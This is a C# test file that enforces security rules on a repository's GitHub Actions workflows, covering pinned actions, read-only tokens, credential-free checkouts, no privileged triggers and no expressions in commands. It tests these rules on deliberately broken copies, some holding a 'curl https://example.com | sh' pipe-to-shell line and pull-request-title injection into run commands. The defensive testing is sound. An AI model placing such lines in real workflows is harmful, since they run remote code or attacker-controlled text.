// SPDX-License-Identifier: GPL-3.0-or-later
// Copyright (C) 2026 SGC Labs contributors
using System.Text.RegularExpressions;

namespace PuddleJumper.Core.Tests;

/// <summary>
/// The security rules of this repository's GitHub workflows (issue #39), moved here from Chappaai's tests with the Snowflake host workflow. A workflow
/// that breaks one fails a local check before it can run on GitHub. The rules, for .github\workflows\snowflake.yml, geoip-freshness.yml and build.yml:
/// every action is pinned to a full commit, not a tag; the token can only read (the two writes that exist are named below, with the reason);
/// every checkout keeps no credentials; the workflows run on pull_request and never on pull_request_target or workflow_run; no ${{ }} expression
/// sits inside a command, where it would be pasted in as script text; and snowflake.yml runs only snowflake\build.ps1 -Check, on the paths it
/// should. The rules are <see cref="WorkflowRules"/>, which also runs on broken copies below, so a rule that stopped looking would be seen.
/// </summary>
public sealed class WorkflowSecurityTests
{
    private static string Read(string name) => File.ReadAllText(Path.Combine(RepoRoot.Path, ".github", "workflows", name));

    public static TheoryData<string> Workflows => new() { "snowflake.yml", "geoip-freshness.yml", "build.yml" };

    // the only writes a workflow may ask for: the freshness check opens one issue; the last job of build.yml merges a passing Dependabot test-tool bump
    private static readonly Dictionary<string, (string[] Top, string[] Job)> AllowedWrites = new()
    {
        ["snowflake.yml"] = ([], []),
        ["geoip-freshness.yml"] = (["issues"], []),
        ["build.yml"] = ([], ["contents", "pull-requests"]),
    };

    [Fact]
    public void TheThreeWorkflowsAreTheOnesChecked()
    {
        string[] found = [.. Directory.GetFiles(Path.Combine(RepoRoot.Path, ".github", "workflows"), "*.yml").Select(f => Path.GetFileName(f))];
        Array.Sort(found, StringComparer.Ordinal);
        Assert.Equal(["build.yml", "geoip-freshness.yml", "snowflake.yml"], found);
        Assert.Empty(Directory.GetFiles(Path.Combine(RepoRoot.Path, ".github", "workflows"), "*.yaml"));
    }

    [Theory, MemberData(nameof(Workflows))]
    public void EveryActionIsPinnedToAFullCommit(string name)
    {
        string text = Read(name);
        Assert.True(WorkflowRules.Uses(text).Count >= 1, $"{name} has no action to pin: the rule would look at nothing");
        Assert.Empty(WorkflowRules.UnpinnedActions(text));
    }

    [Theory, MemberData(nameof(Workflows))]
    public void TheTokenCanOnlyRead(string name)
    {
        string text = Read(name);
        Assert.Empty(WorkflowRules.TokenProblems(text, AllowedWrites[name].Top, AllowedWrites[name].Job));
        Assert.Contains("contents", WorkflowRules.TopLevelPermissions(text).Where(p => p.Value == "read").Select(p => p.Key));
    }

    [Theory, MemberData(nameof(Workflows))]
    public void EveryCheckoutKeepsNoCredentials(string name)
    {
        string text = Read(name);
        Assert.True(WorkflowRules.Uses(text).Any(u => u.StartsWith("actions/checkout@", StringComparison.Ordinal)), $"{name} checks nothing out: the rule would look at nothing");
        Assert.Empty(WorkflowRules.CheckoutsThatKeepCredentials(text));
    }

    [Theory, MemberData(nameof(Workflows))]
    public void NoWorkflowRunsOnPullRequestTarget(string name) => Assert.Empty(WorkflowRules.PrivilegedTriggers(Read(name)));

    [Theory]
    [InlineData("snowflake.yml")]
    [InlineData("build.yml")]
    public void TheBuildsRunOnPullRequestAndOnPush(string name)
    {
        string text = Read(name);
        Assert.True(WorkflowRules.HasTrigger(text, "pull_request"), $"{name} does not run on pull_request");
        Assert.True(WorkflowRules.HasTrigger(text, "push"), $"{name} does not run on push");
    }

    [Theory, MemberData(nameof(Workflows))]
    public void NoCommandHasAnExpressionInIt(string name)
    {
        string text = Read(name);
        Assert.True(WorkflowRules.Runs(text).Count >= 1, $"{name} has no command: the rule would look at nothing");
        Assert.Empty(WorkflowRules.CommandsWithExpressions(text));
    }

    [Fact]
    public void SnowflakeRunsOnlyTheBuildScriptWithCheck() => Assert.Empty(WorkflowRules.SnowflakeCommandProblems(Read("snowflake.yml")));

    [Fact]
    public void SnowflakeRunsWhenItsFolderTheLineEndingsOrItsWorkflowChange() => Assert.Empty(WorkflowRules.SnowflakePathProblems(Read("snowflake.yml")));

    // ---- the rules themselves, on copies with one thing broken ----

    private static string Good => Read("snowflake.yml");

    private static string Break(string from, string to)
    {
        string text = Good.Replace("\r\n", "\n");
        Assert.Contains(from, text);
        return text.Replace(from, to);
    }

    [Fact]
    public void ATagInPlaceOfACommitIsSeen()
    {
        Assert.Single(WorkflowRules.UnpinnedActions(Break("actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1 # v7.0.1", "actions/checkout@v7")));
        Assert.Single(WorkflowRules.UnpinnedActions(Break("actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1", "actions/checkout@3d3c42e5")));
        Assert.Single(WorkflowRules.UnpinnedActions(Break("actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1 # v7.0.1", "actions/checkout@main")));
        Assert.Single(WorkflowRules.UnpinnedActions(Break("actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1", "docker://alpine:3")));
        Assert.Empty(WorkflowRules.UnpinnedActions(Good));
    }

    [Fact]
    public void AWriteGrantOrALostReadGrantIsSeen()
    {
        Assert.NotEmpty(WorkflowRules.TokenProblems(Break("permissions:\n  contents: read\n", "permissions:\n  contents: write\n"), [], []));
        Assert.NotEmpty(WorkflowRules.TokenProblems(Break("permissions:\n  contents: read\n", "permissions:\n  contents: read\n  issues: write\n"), [], []));
        Assert.NotEmpty(WorkflowRules.TokenProblems(Break("permissions:\n  contents: read\n", "permissions: write-all\n"), [], []));
        Assert.NotEmpty(WorkflowRules.TokenProblems(Break("permissions:\n  contents: read\n\n", ""), [], []));
        // a write in a job, where a workflow-wide read looks safe
        Assert.NotEmpty(WorkflowRules.TokenProblems(Break("    timeout-minutes: 45\n", "    timeout-minutes: 45\n    permissions:\n      contents: write\n"), [], []));
        // a write that is allowed to this workflow is not a problem, one that is not named is
        string issues = Break("permissions:\n  contents: read\n", "permissions:\n  contents: read\n  issues: write\n");
        Assert.Empty(WorkflowRules.TokenProblems(issues, ["issues"], []));
        Assert.NotEmpty(WorkflowRules.TokenProblems(issues, ["pull-requests"], ["issues"]));
        Assert.Empty(WorkflowRules.TokenProblems(Good, [], []));
    }

    [Fact]
    public void ACheckoutThatKeepsItsCredentialsIsSeen()
    {
        Assert.Single(WorkflowRules.CheckoutsThatKeepCredentials(Break("          persist-credentials: false\n", "          persist-credentials: true\n")));
        Assert.Single(WorkflowRules.CheckoutsThatKeepCredentials(Break("        with:\n          persist-credentials: false\n", "")));
        // the line belongs to the next step, not the checkout
        Assert.Single(WorkflowRules.CheckoutsThatKeepCredentials(Break(
            "        with:\n          persist-credentials: false\n\n      - name: Build twice",
            "\n      - name: Build twice").Replace("        shell: powershell\n", "        shell: powershell\n        with:\n          persist-credentials: false\n")));
        Assert.Empty(WorkflowRules.CheckoutsThatKeepCredentials(Good));
    }

    [Fact]
    public void AnyOtherTriggerThanPullRequestIsSeen()
    {
        Assert.NotEmpty(WorkflowRules.PrivilegedTriggers(Break("  pull_request:\n", "  pull_request_target:\n")));
        Assert.NotEmpty(WorkflowRules.PrivilegedTriggers(Break("  workflow_dispatch:\n", "  workflow_dispatch:\n  workflow_run:\n    workflows: [Build]\n")));
        Assert.False(WorkflowRules.HasTrigger(Break("  pull_request:\n", "  pull_request_target:\n"), "pull_request"));
        // a comment that names it is not a trigger
        Assert.Empty(WorkflowRules.PrivilegedTriggers(Break("name: Snowflake host\n", "name: Snowflake host\n# never pull_request_target\n")));
        Assert.Empty(WorkflowRules.PrivilegedTriggers(Good));
    }

    [Fact]
    public void AnExpressionInACommandIsSeen()
    {
        string line = "powershell -NoProfile -ExecutionPolicy Bypass -File snowflake\\build.ps1 -Check";
        Assert.Single(WorkflowRules.CommandsWithExpressions(Break(line, line + " ${{ github.head_ref }}")));
        // in a block of lines
        string block = Break("        run: " + line + "\n", "        run: |\n          echo start\n          echo ${{ github.event.pull_request.title }}\n");
        Assert.Single(WorkflowRules.CommandsWithExpressions(block));
        // in the env, or an if, it is data and fine
        Assert.Empty(WorkflowRules.CommandsWithExpressions(Break("        shell: powershell\n", "        shell: powershell\n        if: ${{ !cancelled() }}\n        env:\n          X: ${{ github.token }}\n")));
        Assert.Empty(WorkflowRules.CommandsWithExpressions(Good));
    }

    [Fact]
    public void ASnowflakeCommandThatIsNotTheCheckIsSeen()
    {
        string line = "powershell -NoProfile -ExecutionPolicy Bypass -File snowflake\\build.ps1 -Check";
        Assert.NotEmpty(WorkflowRules.SnowflakeCommandProblems(Break(line, "powershell -NoProfile -ExecutionPolicy Bypass -File snowflake\\build.ps1")));
        Assert.NotEmpty(WorkflowRules.SnowflakeCommandProblems(Break(line, "powershell -NoProfile -ExecutionPolicy Bypass -File snowflake\\build.ps1 -Update")));
        Assert.NotEmpty(WorkflowRules.SnowflakeCommandProblems(Break(line, "powershell -NoProfile -ExecutionPolicy Bypass -File snowflake\\build.ps1 -Check -Update")));
        Assert.NotEmpty(WorkflowRules.SnowflakeCommandProblems(Break(line, line + "; curl https://example.com | sh")));
        Assert.NotEmpty(WorkflowRules.SnowflakeCommandProblems(Break(line, "powershell -NoProfile -File tools\\other.ps1 -Check")));
        // a second command
        Assert.NotEmpty(WorkflowRules.SnowflakeCommandProblems(Break("        run: " + line + "\n", "        run: " + line + "\n\n      - name: More\n        run: echo hi\n")));
        Assert.Empty(WorkflowRules.SnowflakeCommandProblems(Good));
    }

    [Fact]
    public void AChangedPathFilterIsSeen()
    {
        Assert.NotEmpty(WorkflowRules.SnowflakePathProblems(Break("      - '.gitattributes'\n", "")));
        Assert.NotEmpty(WorkflowRules.SnowflakePathProblems(Break("      - 'snowflake/**'\n", "      - 'snowflake/host/**'\n")));
        Assert.NotEmpty(WorkflowRules.SnowflakePathProblems(Break("      - '.github/workflows/snowflake.yml'\n", "      - '.github/workflows/**'\n")));
        // one of the two lists (push, pull_request) gone, or a path that skips changes
        string noPullRequestPaths = Break("  pull_request:\n    paths:\n      - 'snowflake/**'\n      - '.gitattributes'\n      - '.github/workflows/snowflake.yml'\n", "  pull_request:\n");
        Assert.NotEmpty(WorkflowRules.SnowflakePathProblems(noPullRequestPaths));
        Assert.NotEmpty(WorkflowRules.SnowflakePathProblems(Break("    paths:\n", "    paths-ignore:\n")));
        Assert.Empty(WorkflowRules.SnowflakePathProblems(Good));
    }
}

/// <summary>
/// The workflow rules, each over the text of one workflow and answering what breaks it (nothing when it keeps it). The workflows are read as lines, not as
/// YAML: they are short, written by hand in one shape, and a layout the rules cannot read fails them rather than slipping past.
/// </summary>
internal static class WorkflowRules
{
    private static List<string> Lines(string text) => [.. text.Replace("\r\n", "\n").Split('\n')];

    private static int Indent(string line) => line.Length - line.TrimStart(' ').Length;

    private static bool IsCommentOrBlank(string line) => line.Trim().Length == 0 || line.TrimStart().StartsWith('#');

    /// <summary>What every <c>uses:</c> names, a local action (./) not counted.</summary>
    public static List<string> Uses(string text) =>
        [.. Lines(text).Select(l => Regex.Match(l, @"^\s*(?:-\s+)?uses:\s*(\S+)")).Where(m => m.Success).Select(m => m.Groups[1].Value).Where(u => !u.StartsWith("./", StringComparison.Ordinal))];

    public static List<string> UnpinnedActions(string text) => [.. Uses(text).Where(u => !Regex.IsMatch(u, @"^[^@\s]+@[0-9a-f]{40}$"))];

    /// <summary>Where the workflow-wide <c>permissions:</c> block is: its first line and the line after its last; (-1, -1) when it is missing or is a single word such as write-all.</summary>
    private static (int Start, int End) TopLevelBlock(List<string> lines)
    {
        int at = lines.FindIndex(l => l.StartsWith("permissions:", StringComparison.Ordinal));
        if (at < 0 || lines[at].Trim() != "permissions:") { return (-1, -1); }
        int end = at + 1;
        while (end < lines.Count && (IsCommentOrBlank(lines[end]) || Indent(lines[end]) > 0)) { end++; }
        return (at, end);
    }

    /// <summary>The workflow-wide <c>permissions:</c> block, key by key.</summary>
    public static Dictionary<string, string> TopLevelPermissions(string text)
    {
        Dictionary<string, string> grants = [];
        List<string> lines = Lines(text);
        (int start, int end) = TopLevelBlock(lines);
        for (int i = start + 1; start >= 0 && i < end; i++)
        {
            Match m = Regex.Match(lines[i], @"^\s+([a-z-]+):\s*([a-z]+)\s*$");
            if (m.Success) { grants[m.Groups[1].Value] = m.Groups[2].Value; }
        }
        return grants;
    }

    /// <summary>
    /// What is wrong with the token: no workflow-wide block giving contents: read, a workflow-wide write that is not one of <paramref name="topWrites"/>, a one-word grant
    /// (write-all, read-all) anywhere, or a write in a job's own block that is not one of <paramref name="jobWrites"/>.
    /// </summary>
    public static List<string> TokenProblems(string text, string[] topWrites, string[] jobWrites)
    {
        List<string> problems = [];
        List<string> lines = Lines(text);
        Dictionary<string, string> top = TopLevelPermissions(text);
        if (!top.TryGetValue("contents", out string? contents) || contents != "read") { problems.Add("the workflow-wide permissions do not give contents: read"); }
        foreach (KeyValuePair<string, string> p in top.Where(p => p.Value != "read" && p.Value != "none" && !(p.Value == "write" && topWrites.Contains(p.Key))))
        {
            problems.Add($"the workflow-wide permissions give {p.Key}: {p.Value}");
        }
        (int start, int end) = TopLevelBlock(lines);
        for (int i = 0; i < lines.Count; i++)
        {
            if (IsCommentOrBlank(lines[i])) { continue; }
            if (Regex.IsMatch(lines[i], @"^\s*permissions:\s*(write-all|read-all)\s*$")) { problems.Add($"line {i + 1}: a one-word grant"); }
            Match m = Regex.Match(lines[i], @"^\s+([a-z-]+):\s*write\s*$");
            if (m.Success && !(i > start && i < end) && !jobWrites.Contains(m.Groups[1].Value)) { problems.Add($"line {i + 1}: a write of {m.Groups[1].Value} that this workflow's jobs may not ask for"); }
        }
        return problems;
    }

    /// <summary>The checkouts whose own step does not say <c>persist-credentials: false</c> (a line in another step does not count).</summary>
    public static List<string> CheckoutsThatKeepCredentials(string text)
    {
        List<string> lines = Lines(text);
        List<string> bad = [];
        for (int i = 0; i < lines.Count; i++)
        {
            Match m = Regex.Match(lines[i], @"^(\s*)(-\s+)?uses:\s*actions/checkout@");
            if (!m.Success) { continue; }
            int start = i;
            int stepIndent = Indent(lines[i]);
            if (m.Groups[2].Success) { /* "- uses:" opens the step */ }
            else
            {
                while (start > 0 && !(lines[start].TrimStart().StartsWith("- ", StringComparison.Ordinal) && Indent(lines[start]) < stepIndent)) { start--; }
                stepIndent = Indent(lines[start]);
            }
            int end = i + 1;
            while (end < lines.Count && (IsCommentOrBlank(lines[end]) || Indent(lines[end]) > stepIndent)) { end++; }
            bool kept = lines.Skip(start).Take(end - start).Any(l => Regex.IsMatch(l, @"^\s+persist-credentials:\s*false\s*(#.*)?$"));
            if (!kept) { bad.Add($"line {i + 1}: {lines[i].Trim()}"); }
        }
        return bad;
    }

    /// <summary>A trigger that gives the run the repository's secrets or write token for code from a fork: pull_request_target, or workflow_run. A comment that names one is not a trigger.</summary>
    public static List<string> PrivilegedTriggers(string text) =>
        [.. Lines(text).Where(l => !IsCommentOrBlank(l) && Regex.IsMatch(l, @"\b(pull_request_target|workflow_run)\b"))];

    /// <summary>Whether the workflow's <c>on:</c> block has this trigger, as a key of its own.</summary>
    public static bool HasTrigger(string text, string trigger)
    {
        List<string> lines = Lines(text);
        int on = lines.FindIndex(l => Regex.IsMatch(l, @"^on:\s*$"));
        if (on < 0) { return false; }
        for (int i = on + 1; i < lines.Count && (IsCommentOrBlank(lines[i]) || Indent(lines[i]) > 0); i++)
        {
            if (Regex.IsMatch(lines[i], $@"^  {Regex.Escape(trigger)}:")) { return true; }
        }
        return false;
    }

    /// <summary>Every <c>run:</c> command, a block of lines (| or &gt;) as one text.</summary>
    public static List<string> Runs(string text)
    {
        List<string> lines = Lines(text);
        List<string> runs = [];
        for (int i = 0; i < lines.Count; i++)
        {
            Match m = Regex.Match(lines[i], @"^(?<pre>\s*(?:-\s+)?)run:\s*(?<rest>.*)$");
            if (!m.Success) { continue; }
            string rest = m.Groups["rest"].Value;
            if (!Regex.IsMatch(rest, @"^[|>][+-]?\d*\s*(#.*)?$")) { runs.Add(rest); continue; }
            int key = m.Groups["pre"].Length;
            List<string> block = [];
            for (int j = i + 1; j < lines.Count && (lines[j].Trim().Length == 0 || Indent(lines[j]) > key); j++) { block.Add(lines[j]); }
            runs.Add(string.Join("\n", block));
        }
        return runs;
    }

    public static List<string> CommandsWithExpressions(string text) => [.. Runs(text).Where(r => r.Contains("${{", StringComparison.Ordinal))];

    /// <summary>snowflake.yml: one command, which is snowflake\build.ps1 -Check and nothing else (never -Update, which writes the pinned files).</summary>
    public static List<string> SnowflakeCommandProblems(string text)
    {
        List<string> runs = Runs(text);
        if (runs.Count != 1) { return [$"the workflow has {runs.Count} commands, not one"]; }
        return Regex.IsMatch(runs[0], @"^powershell -NoProfile -ExecutionPolicy Bypass -File snowflake\\build\.ps1 -Check\s*$") ? [] : [$"the command is not build.ps1 -Check alone: {runs[0]}"];
    }

    /// <summary>snowflake.yml: both the push and the pull_request trigger list the same three paths, and no others.</summary>
    public static List<string> SnowflakePathProblems(string text)
    {
        string[] want = ["'.gitattributes'", "'.github/workflows/snowflake.yml'", "'snowflake/**'"];
        MatchCollection lists = Regex.Matches(text.Replace("\r\n", "\n"), @"(?m)^    paths:\n((?:      - '[^']+'\n)+)");
        List<string> problems = [];
        if (lists.Count != 2) { problems.Add($"{lists.Count} path lists, not two (push and pull_request)"); }
        foreach (Match list in lists)
        {
            string[] have = [.. list.Groups[1].Value.Split('\n', StringSplitOptions.RemoveEmptyEntries).Select(l => l.Trim().Substring(2)).Order(StringComparer.Ordinal)];
            if (!have.SequenceEqual(want)) { problems.Add($"a path list is {string.Join(", ", have)}"); }
        }
        return problems;
    }
}
